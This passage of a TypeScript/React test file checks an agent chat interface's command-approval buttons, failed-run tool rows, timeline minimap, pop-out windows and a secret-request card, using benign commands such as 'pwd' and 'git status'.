  expect(onRespondToApproval).toHaveBeenLastCalledWith(appRequest, "acceptAlways");
  await click(screen.buttons("More approval options")[0]!);
  await expect.element(page.getByRole("menuitem", { name: "Cancel", exact: true })).toBeVisible();
  await page.getByRole("menuitem", { name: "Always allow this session" }).click();
  expect(onRespondToApproval).toHaveBeenLastCalledWith(commandRequest, "acceptForSession");
  await click(screen.button("Decline"));
  expect(onRespondToApproval).toHaveBeenLastCalledWith(commandRequest, "decline");
  await click(screen.button("Allow once"));
  expect(onRespondToApproval).toHaveBeenLastCalledWith(appRequest, "accept");
  for (const timelineEntries of [entries(), []]) {
    await screen.rerender(
      ui({ timelineEntries, heldApprovalRequestIds: new Set([commandRequest]) }),
    );
    await expect
      .element(screen.getByRole("group", { name: "Command approval" }))
      .not.toBeInTheDocument();
    await vi.waitFor(() => expect(screen.buttons("Approve")).toHaveLength(0));
    await expect
      .element(screen.getByRole("button", { name: "Allow once", exact: true }))
      .toBeVisible();
    await screen.rerender(ui({ timelineEntries }));
    await expect.element(screen.getByRole("group", { name: "Command approval" })).toBeVisible();
    await vi.waitFor(() => expect(screen.buttons("Approve")).toHaveLength(1));
  }
  await screen.rerender(ui({ timelineEntries: [], isWorking: false }));
  await expect.element(screen.getByRole("group", { name: "Command approval" })).toBeVisible();
  await click(screen.button("Approve"));
  expect(onRespondToApproval).toHaveBeenLastCalledWith(commandRequest, "accept");
  await click(screen.button("Deny"));
  expect(onRespondToApproval).toHaveBeenLastCalledWith(appRequest, "decline");
  await screen.rerender(
    ui({
      timelineEntries: [],
      isWorking: false,
      pendingApprovals: [{ ...approvals[0]!, detail: "" }],
    }),
  );
  await expect
    .element(screen.getByLabelText("Command", { exact: true }))
    .toHaveTextContent("Command approval");
  await screen.rerender(ui({ canOperateThread: false }));
  await expect.element(screen.getByRole("button", { name: "Approve", exact: true })).toBeDisabled();
  await vi.waitFor(() =>
    expect(
      screen.buttons("More approval options").every((button) => button.hasAttribute("disabled")),
    ).toBe(true),
  );
  await screen.rerender(ui({ respondingRequestIds: [commandRequest] }));
  await expect.element(screen.getByRole("button", { name: "Approve", exact: true })).toBeDisabled();
  await expect
    .element(screen.getByRole("button", { name: "Allow once", exact: true }))
    .toBeEnabled();
  await screen.rerender(
    ui({ pendingApprovals: [{ ...approvals[0]!, responseCapability: "not_resumable" }] }),
  );
  await expect
    .element(screen.getByText("Provider process is gone. Interrupt or restart the run to respond."))
    .toBeVisible();
  await vi.waitFor(() => expect(screen.buttons("Approve")).toHaveLength(0));
  await screen.rerender(
    ui({ pendingApprovals: [], timelineEntries: entries(true), isWorking: false }),
  );
  await expect
    .element(screen.getByRole("group", { name: "Command approval" }))
    .not.toBeInTheDocument();
  await vi.waitFor(() => expect(screen.text()).not.toContain("Waiting for approval"));
  await screen.getByRole("button", { expanded: false }).click();
  await expect
    .element(screen.getByRole("button", { name: approvals[0]!.detail!, exact: true }))
    .toBeVisible();
  await expect.element(screen.getByText("Open the current tab", { exact: true })).toBeVisible();
});

it("renders lone in-progress tools on settled failed turns in WorkGroupSection", async () => {
  setup();
  const threadId = ThreadId.make("failed-lone-running-thread");
  const at = (second: number) => DateTime.makeUnsafe(`2026-09-20T12:00:0${second}.000Z`);
  const makeItem = (runId: RunId, id: string, ordinal: number, fields: Record<string, unknown>) =>
    ({
      position: ordinal,
      visibility: "local",
      sourceThreadId: threadId,
      sourceItemId: TurnItemId.make(id),
      item: {
        id: TurnItemId.make(id),
        threadId,
        runId,
        nodeId: null,
        providerThreadId: null,
        providerTurnId: null,
        nativeItemRef: null,
        parentItemId: null,
        ordinal,
        status: "completed",
        title: null,
        startedAt: at(ordinal),
        completedAt: at(ordinal),
        updatedAt: at(ordinal),
        ...fields,
      },
    }) as never;

  const foldedRunId = RunId.make("failed-folded-run");
  const foldedEntries = deriveTimelineEntriesFromVisibleTurnItems({
    visibleTurnItems: [
      makeItem(foldedRunId, "prompt-1", 0, {
        type: "user_message",
        messageId: MessageId.make("prompt-1"),
        createdBy: "user",
        creationSource: "web",
        inputIntent: "turn_start",
        text: "Check workspace",
        attachments: [],
      }),
      makeItem(foldedRunId, "cmd-before-error", 1, {
        type: "command_execution",
        status: "running",
        completedAt: null,
        input: "pwd",
        output: "",
      }),
      makeItem(foldedRunId, "failure-1", 2, {
        type: "error",
        status: "failed",
        failure: {
          class: "provider_error",
          message: "The provider stopped this turn.",
          code: null,
          retryable: true,
        },
      }),
    ],
    optimisticMessages: [],
  });

  const props = baseProps();
  await using screen = await renderElement(
    <MessagesTimeline
      {...props}
      timelineEntries={foldedEntries}
      latestRun={{
        runId: foldedRunId,
        status: "failed",
        startedAt: DateTime.formatIso(at(0)),
        completedAt: DateTime.formatIso(at(2)),
      }}
      isWorking={false}
    />,
  );
  await expect.element(screen.getByText("The provider stopped this turn.")).toBeVisible();
  expect(screen.container.querySelector('[data-work-entry-id="cmd-before-error"]')).toBeNull();

  await click(screen.button(/^Worked/));
  await vi.waitFor(() => {
    const row = screen.container.querySelector('[data-work-entry-id="cmd-before-error"]');
    expect(row).not.toBeNull();
    expect(row?.textContent).toContain("pwd");
  });

  const trailingRunId = RunId.make("failed-trailing-run");
  const trailingEntries = deriveTimelineEntriesFromVisibleTurnItems({
    visibleTurnItems: [
      makeItem(trailingRunId, "prompt-2", 0, {
        type: "user_message",
        messageId: MessageId.make("prompt-2"),
        createdBy: "user",
        creationSource: "web",
        inputIntent: "turn_start",
        text: "Inspect status",
        attachments: [],
      }),
      makeItem(trailingRunId, "cmd-preceding", 1, {
        type: "command_execution",
        status: "completed",
        input: "echo start",
        output: "",
        exitCode: 0,
      }),
      makeItem(trailingRunId, "reply-2", 2, {
        type: "assistant_message",
        messageId: MessageId.make("reply-2"),
        text: "Checking status.",
        streaming: false,
      }),
      makeItem(trailingRunId, "cmd-trailing-running", 3, {
        type: "command_execution",
        status: "running",
        completedAt: null,
        input: "git status",
        output: "",
      }),
      makeItem(trailingRunId, "failure-2", 4, {
        type: "error",
        status: "failed",
        failure: {
          class: "provider_error",
          message: "The provider stopped this turn.",
          code: null,
          retryable: true,
        },
      }),
    ],
    optimisticMessages: [],
  });

  await screen.rerender(
    <MessagesTimeline
      {...props}
      routeThreadKey={`${props.routeThreadKey}-trailing`}
      timelineEntries={trailingEntries}
      latestRun={{
        runId: trailingRunId,
        status: "failed",
        startedAt: DateTime.formatIso(at(0)),
        completedAt: DateTime.formatIso(at(4)),
      }}
      isWorking={false}
    />,
  );
  await vi.waitFor(() => {
    const row = screen.container.querySelector('[data-work-entry-id="cmd-trailing-running"]');
    expect(row).not.toBeNull();
    expect(row?.textContent).toContain("git status");
  });
});

it("keeps the selected minimap turn on assistive activation without pointer coordinates", async () => {
  const onSelect = vi.fn();
  const items = Array.from({ length: 4 }, (_, index) => ({
    id: `turn-${index}`,
    rowIndex: index,
    userText: `Prompt ${index + 1}`,
    assistantText: null,
  }));
  const ref = createRef<{
    setCurrentIndex(index: number | null): void;
    setAtEnd(atEnd: boolean): void;
    step(direction: "previous" | "next"): boolean;
  }>();
  await using _screen = await render(
    <div style={{ position: "relative", height: "240px", width: "200px" }}>
      <TimelineMinimap
        ref={ref}
        environmentId={ENVIRONMENT_ID}
        hasPersistentGutter
        hitStrip={{ left: 0, width: 24 }}
        items={items}
        stripMap={new Map()}
        onMarksRegroup={() => {}}
        scrollNode={document.body}
        onSelect={onSelect}
      />
    </div>,
    { router: false },
  );
  const button = document.querySelector<HTMLButtonElement>(
    'button[aria-label^="Jump to message"]',
  )!;
  await act(() => ref.current?.setCurrentIndex(2));
  await act(() => button.focus());
  // The accessibility API dispatches activation with no pointer coordinates.
  await act(() => button.click());
  expect(onSelect).toHaveBeenLastCalledWith(items[2]);
  expect(document.activeElement).toBe(button);
  // Escape clears the preview but leaves focus here, so Enter and Space still pick a turn.
  for (const key of ["{Enter}", " "]) {
    onSelect.mockClear();
    await userEvent.keyboard("{Escape}");
    await userEvent.keyboard(key);
    expect(onSelect).toHaveBeenLastCalledWith(items[2]);
  }
});

it("restores timeline minimap interactivity after mouse release in a thread pop-out", async () => {
  const popoutWindow = window.open("about:blank", "", "popup,width=480,height=320");
  if (popoutWindow === null) throw new Error("expected pop-out window to open");
  using _popout = { [Symbol.dispose]: () => popoutWindow.close() };
  const items = Array.from({ length: 4 }, (_, index) => ({
    id: `turn-${index}`,
    rowIndex: index,
    userText: `Prompt ${index + 1}`,
    assistantText: `Reply ${index + 1}`,
  }));
  await using _screen = await render(
    createPortal(
      <OwnerWindowContext value={popoutWindow}>
        <PortalContainerContext value={popoutWindow.document.body}>
          <div style={{ position: "relative", height: "240px", width: "200px" }}>
            <TimelineMinimap
              ref={createRef()}
              environmentId={ENVIRONMENT_ID}
              hasPersistentGutter
              hitStrip={{ left: 0, width: 24 }}
              items={items}
              stripMap={new Map()}
              onMarksRegroup={() => {}}
              scrollNode={popoutWindow.document.body}
              onSelect={vi.fn()}
            />
          </div>
        </PortalContainerContext>
      </OwnerWindowContext>,
      popoutWindow.document.body,
    ),
    // Renders the minimap alone without routes.
    { router: false },
  );

  const rail = popoutWindow.document.querySelector<HTMLDivElement>(
    '[data-testid="timeline-minimap"] > div > div',
  );
  if (rail === null) throw new Error("expected pop-out minimap rail");
  const PopoutMouseEvent = (popoutWindow as typeof window).MouseEvent;

  await vi.waitFor(() => {
    expect(rail.className).toContain("pointer-events-auto");
  });

  // Dragging across the minimap enters pass-through; releasing in the pop-out restores interactivity.
  await act(async () => {
    rail.dispatchEvent(new PopoutMouseEvent("mousemove", { bubbles: true, buttons: 1 }));
  });
  await vi.waitFor(() => {
    expect(rail.className).toContain("pointer-events-none");
  });

  await act(async () => {
    popoutWindow.dispatchEvent(new PopoutMouseEvent("mouseup", { bubbles: true, buttons: 0 }));
  });
  await vi.waitFor(() => {
    expect(rail.className).toContain("pointer-events-auto");
  });

  // Pressing on the strip and releasing in the pop-out clears the pressed guard for later drags.
  await act(async () => {
    rail.dispatchEvent(new PopoutMouseEvent("mousedown", { bubbles: true, buttons: 1 }));
  });
  await act(async () => {
    popoutWindow.dispatchEvent(new PopoutMouseEvent("mousemove", { bubbles: true, buttons: 0 }));
  });
  await act(async () => {
    rail.dispatchEvent(new PopoutMouseEvent("mousemove", { bubbles: true, buttons: 1 }));
  });
  await vi.waitFor(() => {
    expect(rail.className).toContain("pointer-events-none");
  });

  await act(async () => {
    popoutWindow.dispatchEvent(new PopoutMouseEvent("mouseup", { bubbles: true, buttons: 0 }));
  });
  await vi.waitFor(() => {
    expect(rail.className).toContain("pointer-events-auto");
  });
});

it("captures rendered opening text when replying to a formatted response in a thread pop-out", async () => {
  const popoutWindow = window.open("about:blank", "", "popup,width=640,height=480");
  if (popoutWindow === null) throw new Error("expected pop-out window to open");
  using _popout = { [Symbol.dispose]: () => popoutWindow.close() };

  const markdown = "## Summary\n\nFixed **clamp** in [foo.ts](https://example.com).";
  const at = DateTime.makeUnsafe(CREATED_AT);
  const timelineEntries = deriveTimelineEntriesFromVisibleTurnItems({
    visibleTurnItems: [
      v2Item("assistant_message", {
        id: "popout-reply",
        messageId: MessageId.make("popout-reply"),
        text: markdown,
        streaming: false,
        startedAt: at,
        completedAt: at,
        updatedAt: at,
      }),
    ],
    optimisticMessages: [],
  });

  const replies: ResponseContextRecord[] = [];
  await using _screen = await render(
    createPortal(
      <OwnerWindowContext value={popoutWindow}>
        <PortalContainerContext value={popoutWindow.document.body}>
          <div
            style={{ height: "600px", width: "600px", display: "flex", flexDirection: "column" }}
          >
            <MessagesTimeline
              {...baseProps()}
              timelineEntries={timelineEntries}
              onReplyToResponse={(record) => {
                replies.push(record);
                return true;
              }}
            />
          </div>
        </PortalContainerContext>
      </OwnerWindowContext>,
      popoutWindow.document.body,
    ),
  );

  const replyButton = await vi.waitFor(() => {
    const button = popoutWindow.document.querySelector<HTMLButtonElement>(
      'button[aria-label="Reply to this response"]',
    );
    expect(button).not.toBeNull();
    expect(popoutWindow.document.querySelector("[data-assistant-citation-source]")).not.toBeNull();
    return button!;
  });
  await click(replyButton);

  expect(replies).toHaveLength(1);
  const citation = replies[0]!.citation;
  expect(citation.text).toBe("Summary\n\n\nFixed clamp in foo.ts.");
  expect(findAssistantCitationSourceAnchor(popoutWindow.document, citation)).not.toBeNull();
});

it("focuses the secret input and respects owning-window text selection in a thread pop-out", async () => {
  const popoutWindow = window.open("about:blank", "", "popup,width=640,height=480");
  if (popoutWindow === null) throw new Error("expected pop-out window to open");
  using _popout = { [Symbol.dispose]: () => popoutWindow.close() };
  // Matches threadPopoutStore.ts:makeNodesWithThisDocument so React nodes stay instanceof Element.
  Object.defineProperties(popoutWindow.document, {
    createElement: { value: document.createElement.bind(document) },
    createElementNS: { value: document.createElementNS.bind(document) },
    createTextNode: { value: document.createTextNode.bind(document) },
    createComment: { value: document.createComment.bind(document) },
    createDocumentFragment: { value: document.createDocumentFragment.bind(document) },
  });

  const at = DateTime.makeUnsafe(CREATED_AT);
  const item = {
    id: TurnItemId.make("secret-popout-1"),
    threadId: ThreadId.make("thread-secret-popout"),
    runId: RunId.make("run-1"),
    nodeId: null,
    providerThreadId: null,
    providerTurnId: null,
    nativeItemRef: null,
    parentItemId: null,
    ordinal: 0,
    status: "running" as const,
    title: null,
    startedAt: at,
    completedAt: null,
    updatedAt: at,
    type: "secret_request" as const,
    label: "DEPLOY_TOKEN",
    reason: "Needed to deploy.",
    secretStatus: "pending" as const,
  };

  await using _popoutScreen = await render(
    createPortal(
      <OwnerWindowContext value={popoutWindow}>
        <PortalContainerContext value={popoutWindow.document.body}>
          <SecretRequestCard environmentId={ENVIRONMENT_ID} item={item} visibility="local" />
        </PortalContainerContext>
      </OwnerWindowContext>,
      popoutWindow.document.body,
    ),
    { router: false },
  );

  const input = popoutWindow.document.querySelector<HTMLInputElement>('input[type="password"]');
  const reason = [...popoutWindow.document.querySelectorAll<HTMLElement>("p")].find((node) =>
    node.textContent?.includes("Needed to deploy."),
  );
  if (!input || !reason) throw new Error("expected pop-out secret input and reason");

  // Non-collapsed selection in the main window must not block clicking the card in the pop-out.
  const mainNote = document.body.appendChild(document.createElement("p"));
  mainNote.textContent = "Main window selection";
  using _mainNote = {
    [Symbol.dispose]: () => {
      window.getSelection()?.removeAllRanges();
      mainNote.remove();
    },
  };
  const mainRange = document.createRange();
  mainRange.selectNodeContents(mainNote);
  window.getSelection()?.removeAllRanges();
  window.getSelection()?.addRange(mainRange);

  await click(reason);
  expect(popoutWindow.document.activeElement).toBe(input);

  // Selecting text inside the pop-out card's reason must not steal focus back to the input.
  input.blur();
  window.getSelection()?.removeAllRanges();
  const popoutRange = popoutWindow.document.createRange();
  popoutRange.selectNodeContents(reason);
  popoutWindow.getSelection()?.removeAllRanges();
  popoutWindow.getSelection()?.addRange(popoutRange);

  await click(reason);
  expect(popoutWindow.document.activeElement).not.toBe(input);
  expect(popoutWindow.getSelection()?.isCollapsed).toBe(false);
});

it("fills a secret request field that holds only whitespace from a composer paste", async () => {
  const at = DateTime.makeUnsafe(CREATED_AT);
  const threadId = ThreadId.make("thread-secret-whitespace");
  const item = {
    id: TurnItemId.make("secret-whitespace-1"),
    threadId,
    runId: RunId.make("run-1"),
    nodeId: null,
    providerThreadId: null,
    providerTurnId: null,
    nativeItemRef: null,
    parentItemId: null,
    ordinal: 0,
    status: "running" as const,
    title: null,
    startedAt: at,
    completedAt: null,
    updatedAt: at,
    type: "secret_request" as const,
    label: "DEPLOY_TOKEN",
    reason: "Needed to deploy.",
    secretStatus: "pending" as const,
  };

  await using _screen = await render(
    <SecretRequestCard environmentId={ENVIRONMENT_ID} item={item} visibility="local" />,
    { router: false },
  );

  const input = document.querySelector<HTMLInputElement>('input[type="password"]');
  if (!input) throw new Error("expected secret input");
  await userEvent.type(input, "   ");
  expect(input.value).toBe("   ");
  const save = [...document.querySelectorAll<HTMLButtonElement>('button[type="submit"]')][0];
  expect(save?.disabled).toBe(true);

  // Save treats the field as empty, so a paste from the composer should fill it too.
  const filled = await act(() =>
    fillPendingSecretRequest(ENVIRONMENT_ID, threadId, "sk-test-dummy-value"),
  );
  expect(filled).toBe(true);
  expect(input.value).toBe("sk-test-dummy-value");
});

describe("completed compaction line", () => {
  it("can be opened in a Claude thread", async () => {
    const screen = await renderTimeline([
      work("compaction", {
        label: "Context compacted",
        tone: "info",
        sourceActivityKind: "context-compaction",
        projectedItem: v2Item("compaction", {
          driver: "claudeAgent",
          completedAt: DateTime.makeUnsafe(CREATED_AT),
        }),
      }),
    ]);
    await expect.poll(() => screen.button(/Context compact/)).toBeTruthy();
    expect(screen.button(/Context compact/).getAttribute("aria-expanded")).toBe("false");
    await screen.unmount();
  });
});
